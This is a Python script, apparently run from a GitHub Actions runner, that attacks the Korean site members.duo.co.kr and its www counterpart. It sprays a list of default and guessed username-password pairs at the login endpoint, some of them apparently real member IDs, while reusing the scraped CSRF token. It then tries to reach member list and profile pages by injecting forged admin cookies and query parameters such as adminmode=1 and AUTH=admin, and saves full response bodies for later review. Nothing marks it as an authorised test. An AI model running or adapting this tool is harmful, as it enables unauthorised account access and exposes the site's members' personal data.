"""One-shot members.duo.co.kr recon on a GitHub Actions runner egress.

STDLIB ONLY (no requests / urllib3 / pip). Cookie-persistent opener via
http.cookiejar + urllib. Writes results to out/phase1.json (full bodies) for
local read-back after the run commits it.
"""
import json
import os
import re
import socket
import ssl
import time
import http.client
import http.cookiejar
import urllib.error
import urllib.parse
import urllib.request

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
MBASE = "https://members.duo.co.kr"
WBASE = "https://www.duo.co.kr"

RES = {"started": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
       "egress": {}, "steps": [], "spray": [], "members_pages": [],
       "www_pages": [], "cookiejar": {}}


def ctx_noverify():
    c = ssl.create_default_context()
    c.check_hostname = False
    c.verify_mode = ssl.CERT_NONE
    return c


CJ = http.cookiejar.CookieJar()
OPENER = urllib.request.build_opener(
    urllib.request.HTTPSHandler(context=ctx_noverify()),
    urllib.request.HTTPCookieProcessor(CJ),
)
OPENER.addheaders = [("User-Agent", UA),
                     ("Accept-Language", "ko-KR,ko;q=0.9,en;q=0.8"),
                     ("Accept", "text/html,application/xhtml+xml,"
                                "application/xml;q=0.9,*/*;q=0.8")]


def req(method, url, data=None, headers=None, timeout=30):
    d = data.encode("utf-8") if isinstance(data, str) else data
    r = urllib.request.Request(url, data=d, method=method)
    if headers:
        for k, v in headers.items():
            r.add_header(k, v)
    t0 = time.time()
    try:
        resp = OPENER.open(r, timeout=timeout)
        body = resp.read()
        return {"status": resp.status, "len": len(body),
                "final_url": resp.geturl(),
                "resp_headers": dict(resp.headers),
                "body": body.decode("utf-8", "replace"),
                "elapsed": round(time.time() - t0, 2)}
    except urllib.error.HTTPError as e:
        try:
            body = e.read()
        except Exception:
            body = b""
        return {"status": e.code, "len": len(body), "final_url": url,
                "resp_headers": dict(e.headers) if e.headers else {},
                "body": body.decode("utf-8", "replace"),
                "elapsed": round(time.time() - t0, 2), "httperror": True}
    except Exception as e:
        return {"err": repr(e)[:300],
                "elapsed": round(time.time() - t0, 2)}


def tcp(host, port=443, timeout=12):
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        s.close()
        return "open"
    except Exception as e:
        return "ERR " + repr(e)[:200]


def step(tag, **kw):
    kw["step"] = tag
    kw["ts"] = time.strftime("%H:%M:%S")
    RES["steps"].append(kw)
    print("[%s] %s" % (tag, json.dumps({k: v for k, v in kw.items()
                                        if k != "body"}, ensure_ascii=False)[:400]))


def dump_cookies():
    try:
        out = {}
        for ck in CJ:
            out.setdefault(ck.domain, {})[ck.name] = ck.value
        RES["cookiejar"] = out
    except Exception as e:
        RES["cookiejar"] = {"_err": repr(e)[:200]}


def set_cookie(domain, name, value):
    ck = http.cookiejar.Cookie(
        0, name, value, None, False, domain, True, domain, True,
        None, False, int(time.time()) + 86400, False, None, False, None, None, {})
    CJ.set_cookie(ck)


def parse_inputs(html):
    """Collect name/value of all <input> in the document."""
    fields = {}
    for m in re.finditer(r"<input\b[^>]*>", html or "", re.I):
        tag = m.group(0)
        nm = re.search(r"name\s*=\s*['\"]?([^'\"> ]+)", tag, re.I)
        vl = re.search(r"value\s*=\s*['\"]?([^'\">]*)", tag, re.I)
        if nm:
            fields[nm.group(1)] = vl.group(1) if vl else ""
    return fields


# ---------- 0. runner egress ----------
for probe in ("https://api.ipify.org", "https://api.ip.sb/ip",
              "https://ifconfig.me/ip", "http://ipinfo.io/json"):
    r = req("GET", probe, timeout=20)
    RES["egress"][probe] = {"status": r.get("status"),
                            "body": (r.get("body") or r.get("err") or "")[:200]}
    if r.get("status") == 200:
        break
step("egress", detail=RES["egress"])

# ---------- 1. TCP precheck members:443 ----------
tcpr = tcp("members.duo.co.kr", 443)
RES["tcp_members"] = tcpr
step("tcp_members", result=tcpr)
if tcpr != "open":
    RES["branch"] = "runner_band_blocked_tcp"
    os.makedirs("out", exist_ok=True)
    json.dump(RES, open("out/phase1.json", "w", encoding="utf-8"),
              ensure_ascii=False, indent=1)
    raise SystemExit(0)

# ---------- 2. GET / (oracle: 1571B frameset + ASPSESSIONID) ----------
r = req("GET", MBASE + "/")
RES["root"] = {k: r.get(k) for k in ("status", "len", "final_url", "elapsed", "err")}
RES["root"]["body"] = (r.get("body") or "")[:4000]
sess = "ASPSESSIONID" in json.dumps(RES["cookiejar"]) or "ASPSESSIONID" in r.get("body", "")[:4000]
if r.get("status") == 999 or r.get("len") == 895 or "err" in r:
    RES["branch"] = "runner_band_blocked_http"
else:
    RES["branch"] = "members_reachable"
step("root", status=r.get("status"), length=r.get("len"),
     asp_session=sess, body_head=(r.get("body") or "")[:200])
dump_cookies()
if RES["branch"] == "runner_band_blocked_http":
    os.makedirs("out", exist_ok=True)
    json.dump(RES, open("out/phase1.json", "w", encoding="utf-8"),
              ensure_ascii=False, indent=1)
    raise SystemExit(0)

# ---------- 3. GET /login.asp -> CSRF + hidden fields ----------
time.sleep(1.1)
lg = req("GET", MBASE + "/login.asp")
RES["login"] = {k: lg.get(k) for k in ("status", "len", "final_url", "elapsed")}
RES["login"]["body"] = (lg.get("body") or "")[:8000]
login_fields = parse_inputs(lg.get("body"))
CSRF = login_fields.get("CSRF_TOKEN", "")
step("login", status=lg.get("status"), length=lg.get("len"),
     csrf_found=bool(CSRF), field_names=list(login_fields.keys()))
dump_cookies()

# ---------- 4. POST /main/wproof.asp spray ----------
spray = [
    ("admin", "admin"), ("admin1", "admin1"), ("duo", "duo"),
    ("master", "master"), ("test", "test"),
    ("admin", "admin1234"), ("duo", "duo1234"), ("test", "test1234"),
    ("cool", "cool1234"), ("kysuk", "kysuk1234"), ("fruit018", "fruit018"),
    ("herb1", "herb1234"), ("lavie", "lavie1234"), ("shkim", "shkim1234"),
    ("D003116", "D003116"), ("D004083", "D004083"), ("D011062", "D011062"),
]
for uid, upw in spray:
    time.sleep(1.1)
    body = dict(login_fields)  # keep CSRF + other hidden
    body["u_id"] = uid
    body["u_pwd"] = upw
    body["u_duo_pwd"] = upw
    if not CSRF:
        body.pop("CSRF_TOKEN", None)
    enc = urllib.parse.urlencode(body)
    p = req("POST", MBASE + "/main/wproof.asp", data=enc,
            headers={"Content-Type": "application/x-www-form-urlencoded",
                     "Referer": MBASE + "/login.asp",
                     "Origin": MBASE})
    bo = p.get("body") or ""
    rec = {"u_id": uid, "u_pwd": upw, "status": p.get("status"),
           "len": p.get("len"), "final_url": p.get("final_url"),
           "err": p.get("err"),
           "is_268": p.get("len") == 268,
           "is_3764": p.get("len") == 3764,
           "redirected": (p.get("final_url") or "") != (MBASE + "/main/wproof.asp"),
           "has_adminmode": "adminmode" in bo.lower(),
           "has_logout": ("logout" in bo.lower() or "logoff" in bo.lower()
                          or "로그아웃" in bo),
           "body_head": bo[:600]}
    RES["spray"].append(rec)
    step("spray:%s" % uid, status=rec["status"], length=rec["len"],
         redirect=rec["redirected"], adminmode=rec["has_adminmode"],
         logout=rec["has_logout"])
    dump_cookies()

# ---------- 5. member pages: baseline + adminmode injection ----------
QS_ADMIN = "?adminmode=1&grade=1&mem_grade=1&isadmin=1&AUTH=admin&membersno=1"


def get_page(base, path, qs=""):
    r = req("GET", base + path + qs, timeout=30)
    return {"url": base + path + qs, "status": r.get("status"),
            "len": r.get("len"), "final_url": r.get("final_url"),
            "err": r.get("err"), "body": (r.get("body") or "")}


for uid, upw in spray:  # try login-as then list once for likely-success creds
    pass

# baseline (no adminmode cookie)
paths = ["/htm/html/member/member_list.asp?page=1",
         "/htm/html/member/member_content.asp?no=6357",
         "/htm/html/member/self_view.asp?idno=245"]
for pb in paths:
    if "?" in pb:
        base_path, q = pb.split("?", 1)
        rec = get_page(MBASE, base_path, "?" + q)
    else:
        rec = get_page(MBASE, pb)
    RES["members_pages"].append(rec)
    step("m_base:" + pb.split("?")[0].split("/")[-1], status=rec["status"],
         length=rec["len"])
    time.sleep(1.1)

# with adminmode cookies injected on members + www
for dom in (".members.duo.co.kr", "members.duo.co.kr", ".www.duo.co.kr",
            "www.duo.co.kr", ".duo.co.kr"):
    set_cookie(dom, "adminmode", "1")
    set_cookie(dom, "AUTH", "admin")
    set_cookie(dom, "membersno", "1")
    set_cookie(dom, "grade", "1")
dump_cookies()

for pb in paths:
    if "?" in pb:
        base_path, q = pb.split("?", 1)
        rec = get_page(MBASE, base_path, "?" + q + "&adminmode=1&grade=1&mem_grade=1")
    else:
        rec = get_page(MBASE, pb, QS_ADMIN)
    RES["members_pages"].append(rec)
    step("m_admin:" + pb.split("?")[0].split("/")[-1], status=rec["status"],
         length=rec["len"])
    time.sleep(1.1)

# www host member list with adminmode QS + cookie
for qs in ("?page=1", "?page=1&adminmode=1&grade=1&mem_grade=1&isadmin=1&AUTH=admin&membersno=1"):
    rec = get_page(WBASE, "/htm/html/member/member_list.asp", qs)
    RES["www_pages"].append(rec)
    step("www:" + ("admin" if "adminmode" in qs else "base"),
         status=rec["status"], length=rec["len"])
    time.sleep(1.1)

dump_cookies()
RES["finished"] = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
os.makedirs("out", exist_ok=True)
json.dump(RES, open("out/phase1.json", "w", encoding="utf-8"),
          ensure_ascii=False, indent=1)
print("PHASE1_STD_DONE")
